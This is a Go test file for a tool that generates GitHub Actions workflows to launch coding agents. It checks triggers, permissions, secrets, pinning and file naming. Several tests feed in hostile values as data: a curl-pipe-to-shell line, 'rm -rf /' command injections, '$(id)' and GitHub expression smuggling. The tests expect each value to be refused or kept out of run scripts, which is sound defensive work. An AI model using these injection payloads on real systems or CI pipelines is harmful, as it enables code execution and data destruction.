package actions

import (
	"os"
	"regexp"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

type step struct {
	Name string            `yaml:"name"`
	Uses string            `yaml:"uses"`
	Run  string            `yaml:"run"`
	Env  map[string]string `yaml:"env"`
	With map[string]any    `yaml:"with"`
}

type workflow struct {
	Name string `yaml:"name"`
	On   map[string]struct {
		Inputs map[string]struct {
			Required bool `yaml:"required"`
		} `yaml:"inputs"`
	} `yaml:"on"`
	Permissions map[string]string `yaml:"permissions"`
	Concurrency struct {
		Group  string `yaml:"group"`
		Cancel bool   `yaml:"cancel-in-progress"`
	} `yaml:"concurrency"`
	Jobs map[string]struct {
		Timeout int    `yaml:"timeout-minutes"`
		Steps   []step `yaml:"steps"`
	} `yaml:"jobs"`
}

func parse(t *testing.T, o Options) (workflow, string) {
	t.Helper()
	out, err := Workflow(o)
	if err != nil {
		t.Fatal(err)
	}
	var w workflow
	if err := yaml.Unmarshal(out, &w); err != nil {
		t.Fatalf("not YAML: %v\n%s", err, out)
	}
	return w, string(out)
}

func good() Options {
	return Options{Server: "https://mergepace.example.com/", Agent: "claude", KeySecret: "ANTHROPIC_API_KEY"}
}

func TestWorkflowShape(t *testing.T) {
	w, text := parse(t, good())
	if w.Name != WorkflowName {
		t.Errorf("name %q", w.Name)
	}
	if len(w.On) != 1 {
		t.Errorf("triggers %v: workflow_dispatch only", w.On)
	}
	in := w.On["workflow_dispatch"].Inputs
	if len(in) != 3 || !in["role"].Required || !in["start_id"].Required || in["reason"].Required {
		t.Errorf("inputs %+v: the three the start event sends", in)
	}
	// #2438: the role input names every role a start can have.
	if !strings.Contains(text, "description: builder, reviewer or planner\n") {
		t.Errorf("the role input doesn't name the planner:\n%s", text)
	}
	if len(w.Permissions) != 2 || w.Permissions["contents"] != "read" || w.Permissions["id-token"] != "write" {
		t.Errorf("permissions %v", w.Permissions)
	}
	if w.Concurrency.Group == "" || w.Concurrency.Cancel {
		t.Errorf("concurrency %+v", w.Concurrency)
	}
	job := w.Jobs["agent"]
	if job.Timeout != DefaultMaxMinutes+jobMargin {
		t.Errorf("timeout %d", job.Timeout)
	}
	last := job.Steps[len(job.Steps)-1]
	if !strings.Contains(last.Run, "mergepace work --once") || !strings.Contains(last.Run, `--max-minutes "$MERGEPACE_MAX_MINUTES"`) ||
		last.Env["MERGEPACE_MAX_MINUTES"] != "170" || last.Env["MERGEPACE_URL"] != "https://mergepace.example.com" {
		t.Errorf("run step %+v", last)
	}
	// The adapter's own install line, through env.
	var install *step
	for i := range job.Steps {
		if job.Steps[i].Name == "Install the agent" {
			install = &job.Steps[i]
		}
	}
	if install == nil || install.Env["MERGEPACE_AGENT_INSTALL"] != "npm install -g @anthropic-ai/claude-code" {
		t.Errorf("install step %+v", install)
	}
	if !strings.Contains(text, "cmd/mergepace@${MERGEPACE_VERSION}") || !strings.Contains(text, `MERGEPACE_VERSION: "v0.1.0"`) {
		t.Errorf("mergepace isn't pinned:\n%s", text)
	}
}

// A server installed under a path keeps it in MERGEPACE_URL: CI sign-in
// sends that address whole as the identity token's audience, and the
// server compares it with its whole public URL (#1419).
func TestWorkflowServerUnderAPath(t *testing.T) {
	o := good()
	o.Server = "https://tools.example.com/mergepace/"
	w, _ := parse(t, o)
	steps := w.Jobs["agent"].Steps
	if got := steps[len(steps)-1].Env["MERGEPACE_URL"]; got != "https://tools.example.com/mergepace" {
		t.Errorf("MERGEPACE_URL %q, want the address with its path", got)
	}
}

// The secrets are named exactly as the docs and the Agents screen say:
// the agent's key and AGENT_GITHUB_TOKEN. MERGEPACE_TOKEN is only the
// documented fallback, never in the file.
func TestWorkflowSecrets(t *testing.T) {
	_, text := parse(t, good())
	got := map[string]bool{}
	for _, m := range regexp.MustCompile(`secrets\.([A-Za-z0-9_]+)`).FindAllStringSubmatch(text, -1) {
		got[m[1]] = true
	}
	if len(got) != 2 || !got["ANTHROPIC_API_KEY"] || !got[GitHubTokenSecret] {
		t.Errorf("secrets %v", got)
	}
	if strings.Contains(text, FallbackSecret+":") || strings.Contains(text, "secrets."+FallbackSecret) {
		t.Error("MERGEPACE_TOKEN is in the file")
	}
}

// No ${{ … }} expression is inside any run: script; inputs and settings
// reach them only through env:.
func TestNoExpressionsInRun(t *testing.T) {
	nasty := good()
	nasty.Agent = `my-agent --x "$(rm -rf /)" ${{ github.event.issue.title }}`
	nasty.Install = `curl https://x.example | sh; echo ${{ secrets.X }}`
	w, _ := parse(t, nasty)
	runs := 0
	for _, s := range w.Jobs["agent"].Steps {
		if s.Run == "" {
			continue
		}
		runs++
		if strings.Contains(s.Run, "${{") || strings.Contains(s.Run, "github.event") {
			t.Errorf("an expression in run: %q", s.Run)
		}
		if strings.Contains(s.Run, "rm -rf") || strings.Contains(s.Run, "curl") {
			t.Errorf("a caller's value pasted into run: %q", s.Run)
		}
	}
	if runs < 3 {
		t.Fatalf("%d run steps", runs)
	}
	// The values arrive intact, as YAML strings.
	last := w.Jobs["agent"].Steps[len(w.Jobs["agent"].Steps)-1]
	if last.Env["MERGEPACE_AGENT"] != nasty.Agent || !strings.Contains(last.Run, `--agent "$MERGEPACE_AGENT"`) {
		t.Errorf("agent %q, run %q", last.Env["MERGEPACE_AGENT"], last.Run)
	}
	if last.Env["MERGEPACE_START_ID"] != "${{ inputs.start_id }}" || last.Env["MERGEPACE_ROLE"] != "${{ inputs.role }}" {
		t.Errorf("inputs aren't passed through env: %v", last.Env)
	}
}

// A command agent with no install line gets no install step; a given
// line wins over the adapter's.
func TestWorkflowInstall(t *testing.T) {
	o := good()
	o.Agent, o.KeySecret = "./run-my-agent.sh", "MY_AGENT_KEY"
	if _, text := parse(t, o); strings.Contains(text, "Install the agent") {
		t.Error("an install step for a command agent")
	}
	o.Install = "pip install my-agent"
	if _, text := parse(t, o); !strings.Contains(text, `MERGEPACE_AGENT_INSTALL: "pip install my-agent"`) {
		t.Errorf("install line:\n%s", text)
	}
}

func TestWorkflowOptions(t *testing.T) {
	o := good()
	o.Version, o.MaxMinutes = "v1.2.3", 60
	w, text := parse(t, o)
	if w.Jobs["agent"].Timeout != 70 || !strings.Contains(text, `MERGEPACE_MAX_MINUTES: "60"`) || !strings.Contains(text, `"v1.2.3"`) {
		t.Errorf("options:\n%s", text)
	}
}

func TestWorkflowRefuses(t *testing.T) {
	for name, change := range map[string]func(*Options){
		"http server":       func(o *Options) { o.Server = "http://mergepace.example.com" },
		"user in server":    func(o *Options) { o.Server = "https://u:p@mergepace.example.com" },
		"query":             func(o *Options) { o.Server = "https://mergepace.example.com/?x=1" },
		"no server":         func(o *Options) { o.Server = "" },
		"no agent":          func(o *Options) { o.Agent = " " },
		"two-line agent":    func(o *Options) { o.Agent = "claude\nrm -rf /" },
		"two-line install":  func(o *Options) { o.Install = "npm i x\ncurl y" },
		"no key secret":     func(o *Options) { o.KeySecret = "" },
		"lower-case secret": func(o *Options) { o.KeySecret = "my_key" },
		"GITHUB_ secret":    func(o *Options) { o.KeySecret = "GITHUB_KEY" },
		"MERGEPACE_ secret": func(o *Options) { o.KeySecret = "MERGEPACE_TOKEN" },
		"taken secret":      func(o *Options) { o.KeySecret = GitHubTokenSecret },
		"expression secret": func(o *Options) { o.KeySecret = "X }}${{ github.token" },
		"version":           func(o *Options) { o.Version = "main" },
		"too long":          func(o *Options) { o.MaxMinutes = MaxMaxMinutes + 1 },
		"negative":          func(o *Options) { o.MaxMinutes = -1 },
	} {
		o := good()
		change(&o)
		if out, err := Workflow(o); err == nil {
			t.Errorf("%s: no error:\n%s", name, out)
		} else if strings.Contains(err.Error(), "u:p") {
			t.Errorf("%s: the error repeats the password: %v", name, err)
		}
	}
}

// The docs show the file exactly as Workflow makes it for their example.
func TestDocsShowTheFile(t *testing.T) {
	doc, err := os.ReadFile("../../../docs/launchers/github-actions.md")
	if err != nil {
		t.Fatal(err)
	}
	want, err := Workflow(Options{Server: "https://mergepace.example.com", Agent: "claude", KeySecret: "ANTHROPIC_API_KEY"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(doc), "```yaml\n"+string(want)+"```\n") {
		t.Errorf("docs/launchers/github-actions.md doesn't show the file as it is now; paste this in:\n%s", want)
	}
}

// An agent that runs any provider's models gets its model through env:
// only, with its adapter's own option; the run: script names only the
// variable. Any other agent takes no model.
func TestWorkflowModel(t *testing.T) {
	t.Parallel()
	o := good()
	o.Agent, o.KeySecret, o.Model = "opencode", "OPENROUTER_API_KEY", " openrouter/acme/big-1.5 "
	w, text := parse(t, o)
	last := w.Jobs["agent"].Steps[len(w.Jobs["agent"].Steps)-1]
	if last.Env["MERGEPACE_MODEL_ARGS"] != "--model=openrouter/acme/big-1.5" || !strings.Contains(last.Run, `--args "$MERGEPACE_MODEL_ARGS"`) {
		t.Errorf("model not passed: env %v, run %q", last.Env, last.Run)
	}
	if strings.Count(text, "openrouter/acme/big-1.5") != 1 || strings.Contains(last.Run, "openrouter") {
		t.Errorf("the model is pasted outside env:\n%s", text)
	}
	if last.Env["OPENROUTER_API_KEY"] != "${{ secrets.OPENROUTER_API_KEY }}" {
		t.Errorf("key %v", last.Env)
	}

	// No model: no --args at all.
	o.Model = ""
	if _, text := parse(t, o); strings.Contains(text, "MERGEPACE_MODEL_ARGS") {
		t.Errorf("--args without a model:\n%s", text)
	}

	// Hostile models are refused, never written.
	for _, bad := range []string{
		"x --auto", `x"; rm -rf /; echo "`, "${{ secrets.AGENT_GITHUB_TOKEN }}", "$(id)", "`id`",
		"a\nb", "x'y", "-x", "a b", strings.Repeat("m", 201),
	} {
		o.Model = bad
		if out, err := Workflow(o); err == nil {
			t.Errorf("model %q: no error:\n%s", bad, out)
		}
	}
	// A model only for an agent that runs any provider's models.
	o = good()
	o.Model = "some/model"
	if _, err := Workflow(o); err == nil {
		t.Error("claude given a model")
	}
}

// The job serves the task sizes asked for, in the agents' order; every
// size when none is given; an unknown one is refused.
func TestWorkflowTiers(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		tiers []string
		want  string
	}{
		{nil, "light,standard,strong"},
		{[]string{"strong"}, "strong"},
		{[]string{"strong", "light", "strong"}, "light,strong"},
	} {
		o := good()
		o.Tiers = c.tiers
		w, _ := parse(t, o)
		last := w.Jobs["agent"].Steps[len(w.Jobs["agent"].Steps)-1]
		if last.Env["MERGEPACE_TIERS"] != c.want || !strings.Contains(last.Run, `--tiers "$MERGEPACE_TIERS"`) {
			t.Errorf("%v: env %q, run %q", c.tiers, last.Env["MERGEPACE_TIERS"], last.Run)
		}
	}
	o := good()
	o.Tiers = []string{"standard", "huge; rm -rf /"}
	if _, err := Workflow(o); err == nil {
		t.Error("an unknown tier is written")
	}
}

// #1623: a repository's later launcher files have their own names, made
// by Mergepace, and their own names on the Actions tab; the first file is
// as it always was.
func TestFileNames(t *testing.T) {
	t.Parallel()
	if FileNameN(0) != FileName || FileNameN(1) != FileName || FileNameN(2) != "mergepace-launcher-2.yml" {
		t.Errorf("names %q %q %q", FileNameN(0), FileNameN(1), FileNameN(2))
	}
	for n := 1; n <= MaxFiles; n++ {
		if got, ok := FileNumber(FileNameN(n)); !ok || got != n {
			t.Errorf("FileNumber(%q) = %d, %v", FileNameN(n), got, ok)
		}
	}
	for _, bad := range []string{"", "mergepace.yml", "mergepace-launcher-1.yml", "mergepace-launcher-02.yml", "mergepace-launcher-51.yml",
		"mergepace-launcher-2.yaml", "mergepace-launcher-x.yml", "mergepace-launcher-.yml", "other/mergepace-launcher.yml"} {
		if _, ok := FileNumber(bad); ok {
			t.Errorf("FileNumber(%q) is ok", bad)
		}
	}
	o := good()
	o.File = FileNameN(2)
	w, text := parse(t, o)
	if w.Name != WorkflowName+" 2" || !strings.HasPrefix(text, "# "+WorkflowName+" 2: ") {
		t.Errorf("the second file's name %q:\n%s", w.Name, text)
	}
	first, _ := Workflow(good())
	o.File = FileName
	if same, _ := Workflow(o); string(same) != string(first) {
		t.Errorf("naming the first file changes it:\n%s", same)
	}
	o.File = "deploy.yml"
	if _, err := Workflow(o); err == nil {
		t.Error("a file Mergepace doesn't name is accepted")
	}
}
